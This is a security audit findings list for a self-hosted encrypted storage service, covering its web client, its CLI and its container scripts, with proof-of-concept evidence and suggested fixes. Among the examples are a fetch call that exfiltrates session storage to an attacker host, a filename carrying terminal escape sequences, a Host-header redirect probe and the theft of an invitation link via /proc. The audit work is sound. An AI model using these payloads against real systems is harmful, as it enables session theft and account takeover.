### WEB-3: Session token (and the status keys of other stones) in web storage, readable by any script of the origin

- Severity: Low (see note)
- Status: Open
- Confirmation: CONFIRMED (PoC)
- Found by: RUNE-3; PoC folders: `.claude/scratch/review/rune/`
- Severity note: Single report; defence in depth, no XSS found.
- Where: session.ts:20-33 (`sessionStorage['eds.session']` = token, account name, member ID, in clear); stones.ts:21-30 (`localStorage['rune.stones.<memberId>']` with address and status key of other stones, kept after logout); e2e/device.ts (IndexedDB account key, non-extractable, kept after logout by design); settings.ts, reporter.ts (seen public keys, chamber list in localStorage)
- Attacker position: Hostile content in the browser (XSS; none found) or someone with the device profile.
- Attack: Set `sessionStorage.eds.session` from outside and Rune starts logged in as that Member; the same read is available to any script of the origin. The status keys in localStorage survive logout.
- Evidence: `rune/cdp.mjs`: after `sessionStorage.setItem('eds.session', ...)` and reload the app shows "admin · System Administrator".
- Impact: A future XSS would hand over a token valid for the whole session lifetime (default 480 minutes); status keys remain on shared devices.
- Suggested fix: Keep the token in memory (a reload logs in again, or a short-lived refresh in an HttpOnly cookie); remove or encrypt `rune.stones.*` on logout; add Trusted Types (WEB-4).

### WEB-4: CSP allows `connect-src https:` and has no Trusted Types or COOP, so a future XSS could exfiltrate everything

- Severity: Low (see note)
- Status: Open
- Confirmation: CONFIRMED (PoC: header read from the running stone)
- Found by: RUNE-4, BLACKBOX-12 (partly); PoC folders: `.claude/scratch/review/rune/`, `.claude/scratch/review/blackbox/`
- Severity note: Both Low; the missing-headers half of BLACKBOX-12 is INPUT-5.
- Where: eds-quarkus/src/main/resources/application.properties:96-104 (CSP header)
- Attacker position: Hostile content in a browser (needs an XSS first).
- Attack: Any injected script can `fetch('https://attacker/...', {method:'POST', body: sessionStorage...})`: allowed by `connect-src 'self' https: http://localhost:* http://127.0.0.1:*` (the wildcard exists for the Stones status window, stones.ts:60-66).
- Evidence: `curl -si localhost:18105/` shows that header; no `require-trusted-types-for 'script'`, no `Cross-Origin-Opener-Policy`, no HSTS. Otherwise the CSP is sound (see Checked and found sound).
- Impact: Removes the one barrier between an XSS and data exfiltration; `http://localhost:*` also lets a page talk to any local service.
- Suggested fix: Ship `require-trusted-types-for 'script'; trusted-types default` (the only sinks are the 5 `innerHTML` assignments of constant SVG markup: avatars.ts:67, unavailable.ts:50, call-button.ts:41, chat-pane.ts:683); let the Stones window use a user-set additional connect origin instead of all of https: (or serve a stricter CSP when no stones are configured); add COOP `same-origin` and HSTS in the proxy doc.

### CLI-3: The file name chosen by the server is the local file name; no control, Windows or special-name filtering

- Severity: Low
- Status: Fixed (002936da): the server-chosen name is cleaned, no symlink is followed, `--force` is needed to overwrite.
- Confirmation: CONFIRMED (PoC) for control characters; SUSPECTED for Windows names
- Found by: OPS-3; PoC folders: `.claude/scratch/review/ops/`
- Severity note: Single report.
- Where: eds-cli/internal/service/rune.go:112 (`LocalName` replaces only `/`, `\`, NUL, and "", ".", ".."); used by commands/transfer.go:433, 447 and tui/io.go:439
- Attacker position: Member who names a file.
- Attack: Upload a file named `ev\x1b]0;X\x07\x1b[31m.txt`; the victim runs `tolk get`. On Windows (a supported build target) `NUL`, `CON`, `a:stream` (NTFS alternate data stream) or names with trailing dot or space are not handled (the stone and Tolk's upload accepted `NUL`).
- Evidence: `ls -b` in the download directory showed `ev\033]0;GETPWN\a\033[31m.txt`, mode 0600. Dotfile names are not a vector: Tolk hides them in listings, refuses them on upload, and `tolk get room/.bash_profile` answered "There is no .bash_profile".
- Impact: Files with terminal-hostile names land in the victim's directory (a later `ls` prints the sequences raw); Windows device or stream names can write elsewhere or lose data.
- Suggested fix: In `LocalName` replace control characters and, on Windows, reserved names, `:` and trailing dot or space; derive `.eds-part` names from the sanitised name.

### CLI-4: Invitation link (token and chamber secret) is taken as a command-line argument

- Severity: Low
- Status: Fixed (002936da): the invitation link comes from stdin, an environment variable or a prompt; as an argument it warns.
- Confirmation: CONFIRMED (PoC)
- Found by: OPS-5; PoC folders: `.claude/scratch/review/ops/`
- Severity note: Single report.
- Where: eds-cli/internal/commands/account.go:168-250 (`tolk accept <link>`); RUNNING.md:1385 claims secrets are never taken from a flag
- Attacker position: Another local user of the host (`ps`, /proc), or anyone reading shell history or process accounting.
- Attack: While the invitee is at the passphrase prompt, read /proc/<pid>/cmdline.
- Evidence: `CMDLINE: .../tolk accept http://localhost:18106/#invite=eyJuIjoiYm9iIiwidCI6...` (`ops/acc.py`). The link holds the single-use token (and for a chamber the invite secret), valid 7 days.
- Impact: A local user who sees it can accept the invitation first and take the account (AUTH-5), or read a chamber.
- Suggested fix: Accept the link on standard input or `--link-stdin` (as the passphrases do), or at a prompt; say so in the docs.

### CLI-5: Container passphrase has no strength rule, and TOLK_KDF_ITERATIONS lowers the KDF cost in the release binary

- Severity: Low
- Status: Fixed (002936da): the container passphrase gets the strength rule; the iteration override is gone from release code (minimum 600,000).
- Confirmation: CONFIRMED (PoC)
- Found by: OPS-6; PoC folders: `.claude/scratch/review/ops/`
- Severity note: Single report.
- Where: eds-cli/internal/commands/container.go:17-21, 52-55 (only "not empty"); internal/config/config.go:117 (iterations read from the file without limits)
- Attacker position: Someone with a copy of config.json (backup, synced folder, stolen laptop); an environment that sets TOLK_KDF_ITERATIONS.
- Attack: Offline guessing against PBKDF2-600k of a short passphrase; the container holds every stone passphrase and account key in clear inside.
- Evidence: `tolk init` with a passphrase file holding `a` succeeded; `TOLK_KDF_ITERATIONS=1 tolk init` wrote `"iterations": 1` into config.json (default write 600000). PoC: `ops/`.
- Impact: The container is only as strong as the passphrase chosen, and silently gets a weak KDF if the variable is set (meant for tests).
- Suggested fix: Apply the same entropy rule as the stone (and see CRYPTO-1), warn below a minimum; honour TOLK_KDF_ITERATIONS only in test builds and refuse to open or write containers below a floor (say 100000).

### OPS-1: Plain HTTP stays enabled by default even when a TLS certificate is configured; no HSTS; redirect mode follows the Host header

- Severity: Low
- Status: Fixed (703ce1c1): with a certificate plain HTTP redirects (308) to `eds.public.host`, never the Host header; HSTS on HTTPS.
- Confirmation: CONFIRMED (PoC)
- Found by: HTTP-7; PoC folders: `.claude/scratch/review/http/`
- Severity note: Single report.
- Where: eds-quarkus/src/main/resources/application.properties: `quarkus.http.insecure-requests=${EDS_INSECURE_REQUESTS:enabled}`; no `quarkus.http.hsts` / Strict-Transport-Security anywhere
- Attacker position: Network attacker between client and stone.
- Attack: With EDS_TLS_CERT/KEY set and EDS_INSECURE_REQUESTS unset both ports serve the API; credentials in JSON bodies and the Bearer session are readable on port 8080. With `EDS_INSECURE_REQUESTS=redirect` the redirect target is built from the Host header.
- Evidence: `curl -H 'Host: evil.example' -XPOST localhost:18103/api/v1/members/login?x=1` -> `301 Location: https://evil.example:18443/api/v1/members/login?x=1`; HTTPS responses carry no Strict-Transport-Security. Misconfigured TLS (cert without key, missing file) fails closed at startup; `EDS_INSECURE_REQUESTS=disabled` leaves only HTTPS; TLS 1.0/1.1 refused by JVM defaults. PoC: `http/` (TLS variant on 18443).
- Impact: Downgrade/strip-able first request (inherent to redirect); a malicious Host redirects only the requester themselves; mostly hardening.
- Suggested fix: Default to `redirect` (or `disabled`) as soon as a certificate is configured; add `Strict-Transport-Security` to HTTPS responses; for the redirect use a configured public host name instead of the Host header.

### OPS-2: eds.sh and container-store.sh do not check the ownership or mode of what they use in /tmp

- Severity: Low
- Status: Open
- Confirmation: CONFIRMED (PoC) that no check exists; the attack needs a second local user
- Found by: OPS-7; PoC folders: `.claude/scratch/review/ops/`
- Severity note: Single report.
- Where: accessories/podman/container-store.sh:21-23 (`${XDG_RUNTIME_DIR:-/tmp}/eds-containers-<uid>`, `mkdir -p`, no chmod, no owner check); eds.sh:412 uses `mktemp -d` (sound)
- Attacker position: Another local user of the host, when XDG_RUNTIME_DIR is not set (ssh without a systemd session, cron, some CI).
- Attack: Pre-create `/tmp/eds-containers-<victimuid>` mode 777 or owned by the attacker; Podman's runroot (container state, sockets, lock files) is then in a directory the attacker controls.
- Evidence: With XDG_RUNTIME_DIR unset and a pre-existing mode 777 directory, `edsContainerStore` wrote `runroot = "/tmp/eds-containers-1000"` into storage.conf and went on, directory still drwxrwxrwx. PoC: `ops/lib.sh`.
- Impact: Tampering with or reading the victim's container runtime state; at least denial of service.
- Suggested fix: Create with `install -d -m 700` and verify owner and mode as Tolk does for its socket directory; fall back to a directory under the project when XDG_RUNTIME_DIR is missing.

### OPS-3: eds.sh creates the logs directory and log files readable by other users; eds.env mode is neither set nor checked

- Severity: Low
- Status: Open
- Confirmation: CONFIRMED (PoC) for the logs; SUSPECTED for the eds.env content
- Found by: OPS-8; PoC folders: `.claude/scratch/review/ops/`
- Severity note: Single report.
- Where: eds.sh:821 (`mkdir -p "${logsDir}"` without umask; the `stone` script uses `umask 077` at :1133); RUNNING.md:281-296 (eds.env holds `EDS_DB_PASSWORD`, no `chmod 600` advice, eds.sh never checks it)
- Attacker position: Local user of the host.
- Attack: Read the logs directory and eds.env.
- Evidence: `accessories/podman/logs` is `drwxrwxr-x`, eds.log `-rw-r--r--`. The log content holds route timings and thread names only; no account names, sessions, tokens or credentials appeared, also not after hostile login/JSON/header requests. eds.env is whatever the editor's umask gives.
- Impact: Logs are low value today; the database password in eds.env may be world-readable.
- Suggested fix: `umask 077` for the logs directory in eds.sh, warn in `eds.sh start` when eds.env is not 600, add the chmod to RUNNING.md.

### OPS-4: Container hardening is minimal (default capabilities, writable root file system, writable jar, unpinned base image, no process-level flags)

- Severity: Low (see note)
- Status: Open
- Confirmation: SUSPECTED (read from Containerfile and run arguments; no container was started)
- Found by: OPS-9, CRYPTO-19 (partly); PoC folders: `.claude/scratch/review/ops/`, `.claude/scratch/review/crypto/`
- Severity note: Both Info/Low; kept Low. The heap-wiping half of CRYPTO-19 is CRYPTO-6.
- Where: accessories/podman/Containerfile:44-47 (`chown -R eds:eds /app` makes the jar writable by the app user), :20 (`FROM ...:25-jre-alpine` by tag, `apk upgrade` at build time), plain `java -jar` (no -XX:+DisableAttachMechanism, no `ulimit -c 0`, no -XX:+ExitOnOutOfMemoryError, no swap policy); eds.sh:826-836 and accessories/podman/stone:1140-1150 (no `--cap-drop=ALL`, `--security-opt no-new-privileges`, `--read-only` with a tmpfs, `--pids-limit`, memory limit); Containerfile sets `QUARKUS_MANAGEMENT_HOST=0.0.0.0`
- Attacker position: Someone who gets code execution in the stone process; anyone with a core or heap dump.
- Attack: n/a (reading).
- Evidence: Reading only. The user is non-root (UID 1001, rootless Podman, `keep-id`), which is good.
- Impact: A compromised process can rewrite /app/eds.jar for persistence and keeps NET_RAW and other default capabilities; core dumps and attach expose secrets (CRYPTO-6); the management port (health only) is bound to every interface in the container: not published by eds.sh or `stone`, but exposed pod-wide in Kubernetes or with `--network host`.
- Suggested fix: `COPY --chown=root:root --chmod=444` for the jar; run with `--cap-drop=ALL --security-opt=no-new-privileges --read-only --tmpfs /tmp`, resource limits, `ulimit -c 0`, no attach, no swap; pin the base image by digest.

### OPS-5: Supply chain gaps: no Go vulnerability scan, no Maven wrapper checksum, unverified Node download, CI actions not pinned

- Severity: Low
- Status: Open
- Confirmation: CONFIRMED (read of the files)
- Found by: OPS-10; PoC folders: `.claude/scratch/review/ops/`
- Severity note: Single report.
- Where: .github/workflows/build.yml (actions by mutable tag `@v4`, `@v0`, `@v6`; `permissions:` block commented out at lines 9-10; Grype scans the Maven, npm and container SBOMs only: no govulncheck or Go SBOM for Tolk, which ships binaries); .mvn/wrapper/maven-wrapper.properties (no `distributionSha256Sum`); eds.sh:594 (`curl` of the Node archive from nodejs.org without a check against SHASUMS256); eds-cli/target/dist/SHA256SUMS is unsigned
- Attacker position: Compromise of an action, the Maven mirror path, or the download.
- Attack: n/a (configuration review).
- Evidence: Reading only. Pinning itself is good: package.json has exact versions, vendor/ holds the Go modules (go.mod pins bubbletea 2.1.0, lipgloss 2.0.6, x/term 0.48.0, x/sys 0.50.0), Maven versions are properties, Tolk is built with go1.26.8. CVE databases could not be checked offline, so no known-vulnerable version is claimed.
- Impact: A changed action or Node archive runs in the build; a vulnerable Go module in Tolk is not noticed.
- Suggested fix: Uncomment `permissions: contents: read`, pin actions by commit SHA, add `govulncheck` and a Go SBOM to CI, add the wrapper checksum, verify the Node archive against SHASUMS256, sign the release checksums.

### OPS-6: Failed logins, locks and busy answers leave no audit trail

- Severity: Low
- Status: Open
- Confirmation: CONFIRMED (PoC)
- Found by: CRYPTO-15; PoC folders: `.claude/scratch/review/crypto/`
- Severity note: Single report.
- Where: services/CommonService.java:runRequest (a refused login is `INFO ... completed in N ms`, no name, no result), core/AuthLimitBean (no log), PassphraseLimit (summary line only)
- Attacker position: Logs / operator view (detection gap).
- Attack: n/a.
- Evidence: stone.log after hundreds of wrong logins and a lock: only `INFO .../members/login completed in 233 ms`, identical to a success; the lock itself is not logged. PoC: `crypto/stone.log`.
- Impact: Brute-force attempts, a lock of the administrator and enumeration (AUTH-3) cannot be seen or alerted on.
- Suggested fix: Log (without passphrase or session) the outcome, account (hashed or trimmed), source address and lock state of every refused credential check at WARN with a rate limit.

### CRYPTO-6: Secrets are not wiped from the heap

- Severity: Info (see note)
- Status: Open
- Confirmation: SUSPECTED (code reading)
- Found by: CRYPTO-19; PoC folders: `.claude/scratch/review/crypto/`
- Severity note: Single report; its container-flag half is OPS-4.
- Where: jce/Crypto.java:derivePasswordKey (PBEKeySpec not cleared; the key lives in SecretKeySpec which cannot be wiped; JSON turns passphrase and session token into Strings before the byte[]), jce/MasterKey.java (`lock()` only drops the reference), CircleRotations/RotationBean (unwrapped Circle Secrets stay in memory for a job)
- Attacker position: Anyone who obtains a heap dump, core dump or swap page of the stone.
- Attack: n/a (code reading).
- Evidence: Code reading only.
- Impact: A heap dump, core dump or swap page holds the MasterKey, Circle Secrets, session keys and recent passphrases. Normal for a JVM, but it should be an explicit operator requirement (no swap, no core dumps, no attach, restricted ptrace).
- Suggested fix: Document the requirement; clear PBEKeySpec; keep long-lived keys in a Destroyable wrapper where possible.

### CRYPTO-7: Key derivation details deviate from common practice

- Severity: Info
- Status: Open
- Confirmation: SUSPECTED (code reading)
- Found by: CRYPTO-20; PoC folders: `.claude/scratch/review/crypto/`
- Severity note: Single report.
- Where: Crypto.java:generateSecretChars (each byte cast to a char: bytes at or above 0x80 become U+FF80..U+FFFF, which PBEKeySpec UTF-8 encodes as three bytes, so the PBKDF2 input is not the passphrase bytes and cannot be reproduced by another implementation); no Unicode normalisation of passphrases; KeyAlgorithm.PBE_GCM_256 is PBKDF2-HMAC-SHA512 (not memory-hard; OWASP accepts it at 210000 iterations, prefers Argon2id); MasterKey.peersKey roots a derivation in the HMAC subkey instead of HKDF-Expand from the PRK; StatusManager.checksum stores status keys as unkeyed SHA-512 (256-bit random keys, safe but inconsistent with the HMAC-by-MasterKey used for sessions and invitations); entropy-estimator input beyond 512 symbols is ignored
- Attacker position: n/a (portability and design review).
- Attack: n/a.
- Evidence: Code reading only.
- Impact: Interoperability and portability (a client cannot derive the same key; a passphrase typed on two platforms in different Unicode forms fails); no direct break.
- Suggested fix: Pass UTF-8 bytes to a PBKDF2 implementation directly or normalise NFKC and encode UTF-8; plan Argon2id for the next format version while the schema is not frozen.

### CRYPTO-8: What the database shows without the MasterKey: names and exact sizes in clear

- Severity: Info
- Status: By design
- Decision (owner, 2026-11-30): a certain level of unencrypted metadata is allowed. Content must be encrypted; names may stay as they are, as that is feature dependent. A feature which needs more privacy adds a dot folder at the root holding encrypted metadata and shows an anonymised file name, which the view replaces with the real one (the idea for a secured file exchange and for a ticket feature with files and a chat per ticket). Exact sizes were not discussed: padding to chunk or bucket sizes stays an optional hardening, owner decides. SECURITY.md should state which metadata is in clear.
- Confirmation: SUSPECTED (schema reading)
- Found by: CRYPTO-22; PoC folders: `.claude/scratch/review/crypto/`
- Severity note: Single report.
- Where: eds-core/src/main/resources/META-INF/eds-schema.sql: eds_metadata.name/name_lower (clear except in "chambers"), eds_members.name/settings/avatar, eds_circles.name, eds_data_parts length (plaintext + 16 bytes per 64 KiB chunk + 44 header, no padding), sanity checksum (SHA-512 of the ciphertext, not a MAC)
- Attacker position: Someone with read access to the database.
- Attack: Read the tables.
- Evidence: Schema reading only.
- Impact: A database reader sees folder/file names, Circle names, membership and exact object sizes; encryption protects content, not structure.
- Suggested fix: State it in SECURITY.md; optional padding to chunk or bucket sizes; encrypt names unless the client handles them (chambers).

### CRYPTO-9: Download token is a bearer secret in the URL query, valid 60 minutes by default

- Severity: Info (see note)
- Status: Open
- Confirmation: CONFIRMED (PoC)
- Found by: CRYPTO-18, BLACKBOX-14 (partly); PoC folders: `.claude/scratch/review/crypto/`, `.claude/scratch/review/blackbox/`
- Severity note: Both Info. Contradiction: CRYPTO-18 says 60 minutes, BLACKBOX-14(e) says about 1-2 minutes; the code default is 60 minutes (checked). CRYPTO-18 also says the content responses lack Cache-Control and Referrer-Policy; HTTP-10, RUNE and the code (DataService.java:272-278) show `private, no-store` and `no-referrer` are sent on them.
- Where: managers/MediaManager.java:downloadToken/openDownloadToken, services/DataService (GET /data/{id}/content?token=); StandardSetting DOWNLOAD_TOKEN_LIFETIME = 60 minutes
- Attacker position: Anyone who sees a URL (browser history, proxy, access log).
- Attack: A token from `POST /data/{id}/token` opens `GET /data/{id}/content?token=...` (200, content) for anyone holding the URL.
- Evidence: It holds the one object key, is sealed with the MasterKey wrap key and the object id as AAD, and is refused after the Trustee is removed (`403 ... not permitted to Fetch Data`) and after its Session ends; binding, expiry and revocation hold (AUTHZ, HTTP and RUNE checked the same). PoC: `crypto/`.
- Impact: URLs end up in history, proxies and access logs; the object stays readable to whoever has the URL until expiry.
- Suggested fix: Shorter default (a few minutes); keep the token out of request logs.

### INPUT-8: Display names can copy another Member's name

- Severity: Info (see note)
- Status: Open
- Confirmation: CONFIRMED (PoC)
- Found by: AUTHZ-7; PoC folders: `.claude/scratch/review/authz/`
- Severity note: Single report. The owner's recorded decision is that display names are not unique, never empty, plain text, with "(username)" only in the room member view; listed Open because of the rule that everything starts Open.
- Where: ProcessMemberManager.applyDisplayName, AbstractRequest.checkValidDisplayName (not unique by decision)
- Attacker position: Authenticated Member.
- Attack: `updateMember` with `displayName: "alice"` or `"System Administrator"`.
- Evidence: Accepted (`erin` shown as `alice`); only Cc and Cf characters are refused; in the trustee list the account name is a separate field. PoC: `authz/`.
- Impact: Impersonation in clients which show only the display name (chat, calendar); with AUTH-7 one person can make many such identities.
- Suggested fix: Keep the "(username)" suffix wherever the display name is shown next to other people's content; consider refusing a display name equal to another Member's account name.

### INPUT-9: Adding a pending-invitation account as Trustee (or Circle administrator) ends in HTTP 500 with an internal message

- Severity: Info
- Status: Fixed (b4007a18): a clean refusal for an account with a pending invitation.
- Confirmation: CONFIRMED (PoC)
- Found by: AUTHZ-8; PoC folders: `.claude/scratch/review/authz/`
- Severity note: Single report.
- Where: ProcessTrusteeManager.addTrustee (`dao.find(MemberEntity.class, memberId)` accepts the marker row of an invitation), wrapCircleKey -> MemberKeyPair.Public.fromArmored; same for `createCircle` with `memberId` of the System Administrator
- Attacker position: Circle administrator.
- Attack: `POST /circles/{c}/trustees` with the `memberId` of an account that only has a pending invitation (from `GET /members`).
- Evidence: `{'returnCode': 591, 'returnMessage': 'The public keys could not be read: Invalid length in key encoding.', '_http': 500}`; the transaction is rolled back. PoC: `authz/`.
- Impact: A 500 and a message about the key encoding; shows that marker rows are not excluded from the Member lookups.
- Suggested fix: Refuse accounts with a pending invitation in `addTrustee` and `createCircle(memberId)` with a normal 4xx answer.

### INPUT-10: Unauthenticated disclosure of version, database engine, persistence and storage ceiling; full OpenAPI document exposed

- Severity: Info
- Status: Open
- Confirmation: CONFIRMED (PoC)
- Found by: HTTP-9; PoC folders: `.claude/scratch/review/http/`
- Severity note: Single report.
- Where: POST /api/v1/version (VersionService.java), GET /api/v1/openapi.json (EDSOpenApiFilter, 525 KB)
- Attacker position: Anonymous network client.
- Attack: `curl -XPOST -H 'content-type: application/json' -d '{}' localhost:18103/api/v1/version`.
- Evidence: `{"returnCode":200,"version":"2.0-SNAPSHOT","database":"H2","persistent":false,"storageCeiling":2147483648,...}`; `/api/v1/openapi.json` 200 anonymously. /q/openapi, /q/swagger-ui, /q/metrics, /q/dev, /q/arc all 404. PoC: `http/`.
- Impact: Fingerprinting of version for targeted attacks.
- Suggested fix: Acceptable by design for clients (feature negotiation); optionally drop `database`/`persistent`/`storageCeiling` for anonymous callers.

### INPUT-11: Default eds.cors.value is http://localhost

- Severity: Info
- Status: Fixed (703ce1c1): the default of `eds.cors.value` is empty.
- Confirmation: CONFIRMED (PoC)
- Found by: HTTP-11; PoC folders: `.claude/scratch/review/http/`
- Severity note: Single report.
- Where: setting eds.cors.value (default "http://localhost"); OriginFilter.java
- Attacker position: Hostile page served from http://localhost (port 80) on the user's machine.
- Attack: Origin `http://localhost` gets `Access-Control-Allow-Origin`; other origins and `null` get none (also preflight). No cookies are used, so a Bearer token is still needed.
- Evidence: curl with `Origin: https://evil.example` and `Origin: null`: no Access-Control-* headers.
- Impact: Negligible; the attacker still needs a token.
- Suggested fix: Default to empty (no cross-origin), set explicitly per stone.

### INPUT-12: Assorted API behaviour which differs from the documentation

- Severity: Info (see note)
- Status: Open
- Confirmation: CONFIRMED (PoC)
- Found by: BLACKBOX-14; PoC folders: `.claude/scratch/review/blackbox/`
- Severity note: Single report, items (a)-(g); item (e) is CRYPTO-9. Contradiction: item (d) says reusing the same passphrase is accepted, CRYPTO (checked sound) says the new passphrase may not equal the old one; the code (ProcessMemberManager.java:127-131) refuses it only while `mustChangePassphrase` is set, so both are partly right.
- Where: various: MemberService invalidate, ProcessMemberManager, entry update, OpenAPI texts
- Attacker position: Authenticated Member / System Administrator.
- Attack: n/a (observations).
- Evidence: (a) `POST /members/invalidate` ignores `memberId` and invalidates the caller (the OpenAPI text says the id names the Member to invalidate); (b) a Member who is the last in a Circle cannot be deleted or invalidated, so the System Administrator cannot remove a hostile account that is the only Trustee of a Circle without deleting the Circle; (c) entry `kind` change on `PUT .../entries/{id}` is silently ignored with a success message; (d) reusing the same passphrase as new passphrase is accepted outside the must-change case; logout does not end other sessions (a new passphrase does); (e) download tokens in the URL (CRYPTO-9); (f) all failures of the POST operations answer HTTP 200 with the code in the body; (g) first-claim and login answers are equal for unknown and wrong passphrase, timing equal (0.24 s vs 0.26 s median).
- Impact: Surprises and misleading docs, no direct exploit.
- Suggested fix: Align the OpenAPI text with behaviour for (a), return 405 or the real kind for (c), and decide on (b) with a "disable account" state (note DATA-2 is the opposite case: the last administrator may leave).

### DATA-5: Integer identities (eds_sessions.id and all others) are 32 bit

- Severity: Info (see note)
- Status: Open
- Confirmation: SUSPECTED (arithmetic, not run; confirm with `alter sequence ... restart with 2147483640` on eds_sessions then login)
- Found by: DATA-7; PoC folders: `.claude/scratch/review/data/`
- Severity note: Single report. Needs a decision before go-live: afterwards every change needs a migration.
- Where: eds-schema.sql (`INTEGER GENERATED BY DEFAULT AS IDENTITY` for every table; `eds_sessions` is written at each login, `eds_data` at each upload/replace)
- Attacker position: Authenticated Member (login loop); long-term operation.
- Attack: Each login inserts a session row; 2^31 ids are used up in years at a few logins per second per core, sooner on a busy stone with many uploads; then every insert fails.
- Evidence: None (arithmetic).
- Impact: Long-term failure of login or upload; the stone is unusable until the column is migrated.
- Suggested fix: BIGINT identities now, before go-live.


### DATA-6: Data encrypted just as a rotation starts: the Trustee is unwrapped before the Circle lock

- Severity: Low
- Status: Open (pinned for later analysis)
- Confirmation: SUSPECTED (reading only; nobody has run it)
- Found by: the fix of DATA-1 (its report: `MediaManager` and `ProcessDataManager` unwrap the Trustee before the Circle lock; not reviewed whether data encrypted while a rotation starts is covered)
- Where: managers/MediaManager.java, managers/ProcessDataManager.java (the Trustee's copy of the Circle secret is unwrapped, and used to encrypt, before the Circle is locked)
- Attacker position: none needed; ordinary use (a rotation starting while a Member adds or replaces content)
- Attack: a request unwraps the Circle secret K1 from the Trustee, a rotation then begins and re-wraps to K2 under the lock, and the request encrypts the new content with K1 and stores it; the content is then under a secret which the rotation did not re-encrypt (or re-encrypted with the wrong one)
- Evidence: none yet
- Impact: if real, content which can't be opened after the rotation ends (the same kind of damage as DATA-1, for one object)
- Suggested fix: to analyse first: take the Circle lock (or re-read the key version under the lock) before encrypting, as the other writers do now; a deterministic race test like those of DATA-1


### DATA-7: A download prepared just before a rotation ends answers 500

- Severity: Low
- Status: Fixed (0ad136d8): when the content or its key changed between the preparation and the start of the stream, and nothing was written yet, the download is prepared again (at most twice) and streamed if the answer is the same (ETag, status, length, range, type, disposition); a replaced content answers 503 SERVICE_BUSY with a fixed message, and a download token which the rotation ended answers 401 as before; none is a 500. Tests prepare a download, run the rotation to its end, and stream (they fail without the fix).
- Confirmation: CONFIRMED (the stone log of a failed `TwoStonesIT` run: `ContentStreamer$ContentException: The content changed while the download started`, answered as 500 with an error id; the test failed once in about six verifications)
- Found by: the final verification of 2026-12-01 (`TwoStonesIT`, 'a read through the second stone during the rotation'); it is the intermittent failure which the first fresh review of the tests had seen and not explained
- Where: eds-core/.../stream/ContentStreamer.java (stream start check), services/DataService.java
- Attacker position: none needed; a Member reading content while a rotation of the Circle starts (scheduled or after a Trustee left)
- Attack: the download unwraps the Circle secret and prepares its response; the rotation re-encrypts the content in place (header and ETag unchanged); the stream starts and refuses, correctly, to read chunks under two secrets
- Impact: an occasional failed download during a rotation, with a 500 and an error id
- Suggested fix: as built

### WEB-5: `acc` of a location entry is not validated as a number

- Severity: Info
- Status: Open
- Confirmation: SUSPECTED (reading only)
- Found by: RUNE-6; PoC folders: `.claude/scratch/review/rune/`
- Severity note: Single report.
- Where: features/location.ts:25-29 (isPosition checks lat, lon, at, not acc or note types), :41-43 (geoLink puts `acc` into the `geo:` URI), components/location-pane.ts:128-131
- Attacker position: Circle member who can write the location feature.
- Attack: `acc` as a string such as `"5;crs=x"` is appended to the geo: link; the scheme is fixed `geo:` and `href` is set with setAttribute, so no scheme change or markup is possible.
- Evidence: Reading only; lat and lon are number-checked and `Math.abs`-bounded.
- Impact: A geo URI parameter injection at most; no script.
- Suggested fix: Require `typeof acc === 'number' && isFinite(acc)` in isPosition and `note` to be a string with a length limit.

### CLI-6: Tolk agent has no peer check; same-user processes get sessions and E2E account keys

- Severity: Info
- Status: Open (partly fixed in 002936da): the kernel peer check (Linux, macOS), a private socket and a non-dumpable agent are in; a process of the same user can still use the agent, as with ssh-agent.
- Confirmation: SUSPECTED (by design, like ssh-agent)
- Found by: OPS-11; PoC folders: `.claude/scratch/review/ops/`
- Severity note: Single report.
- Where: eds-cli/internal/agent/agent.go:134-198 (ops `session`, `secrets`, `load`), socket.go (directory 0700 and owner check, socket 0600 after a short umask window)
- Attacker position: Any process of the same user (malware, a plugin, a sandboxed app with the same UID).
- Attack: Talk to the agent socket.
- Evidence: Reading only.
- Impact: It can take bearer tokens, the account key for chambers and the status key, and replace the container (`load`); the agent process is not marked non-dumpable.
- Suggested fix: SO_PEERCRED check, `prctl(PR_SET_DUMPABLE,0)`, create the socket with umask 077 before `listen`, document the trust boundary.

### CLI-7: Downloads in Tolk are unbounded and follow the server blindly (disk fill, symlink through partial-file side files)

- Severity: Info
- Status: Fixed (002936da): downloads are bounded and written safely; an interrupted network download keeps its part for resuming.
- Confirmation: SUSPECTED
- Found by: OPS-12; PoC folders: `.claude/scratch/review/ops/`
- Severity note: Single report.
- Where: eds-cli/internal/client/client.go:50 (`Content: &http.Client{}` without limit), commands/transfer.go:484-520 (`.eds-part` and `.eds-part.etag` next to the target, `os.OpenFile` follows an existing symlink)
- Attacker position: Hostile stone; a local user who can plant a symlink in a shared download directory.
- Attack: A hostile stone sends an endless body; a planted `name.eds-part` symlink makes Tolk write through it.
- Evidence: Reading only.
- Impact: Disk fill; writing through a planted symlink.
- Suggested fix: `O_NOFOLLOW`/`O_EXCL` for the part file, optional size cap by the announced total.

### OPS-7: Documentation versus reality

- Severity: Info
- Status: Open
- Confirmation: CONFIRMED (read and run)
- Found by: OPS-13; PoC folders: `.claude/scratch/review/ops/`
- Severity note: Single report.
- Where: RUNNING.md:1385-1388 ("Passphrases are never taken from a flag or another environment variable": true for passphrases, but the invitation link in argv, CLI-4, and `TOLK_KDF_ITERATIONS`, CLI-5, are not mentioned); RUNNING.md:281 (eds.env "holds the password" without the file mode, OPS-3); RUNNING.md:419 (the API listens on every address with `java -jar` and plain HTTP is `enabled` by default: documented, confirmed `*:18106`)
- Attacker position: n/a.
- Attack: n/a.
- Evidence: Kept claims, all tested: management port bound to 127.0.0.1 with `java -jar` and showing only health (/q/metrics, /q/openapi, /q/swagger-ui, /q/dev, /q/info 404); masterkey file mode 600 from `masterkey generate`; MasterKey passed by mount, not command line; config file 0600 in a 0700 directory, written by temp file and rename; "Nothing decrypted is written to disk" (the agent gets the container over a stdin pipe).
- Impact: Misleading documentation.
- Suggested fix: Add the three points to RUNNING.md or fix the behaviour; also say that the brute-force lock is off by default (AUTH-1), that a proxy rate limit is needed (AVAIL-2) and that the first request claims a fresh stone (ACCESS-4).

## Checked and found sound

Grouped by topic; each bullet names the reviewers who tried it.

- Access control matrix on data (AUTHZ, BLACKBOX): metadata, content download, download token, folder listing, upload, thumbnail, update/rename, copy and move to a Circle, delete, each from a Member of no Circle, READ, WRITE, another Circle's administrator and the System Administrator (not a Trustee): only WRITE and ADMIN may write; READ may read and make tokens; the others get 403/404 on every cell, and a foreign object gives the same answer as an unknown id (no existence oracle for data, folders, features, entries; a foreign `folderId`/`targetFolderId` answers \"not a folder\"). Mixed ids (READ in c1, WRITE in c2) cannot be used to change an object of c1; ADD with a folder of another Circle is refused.
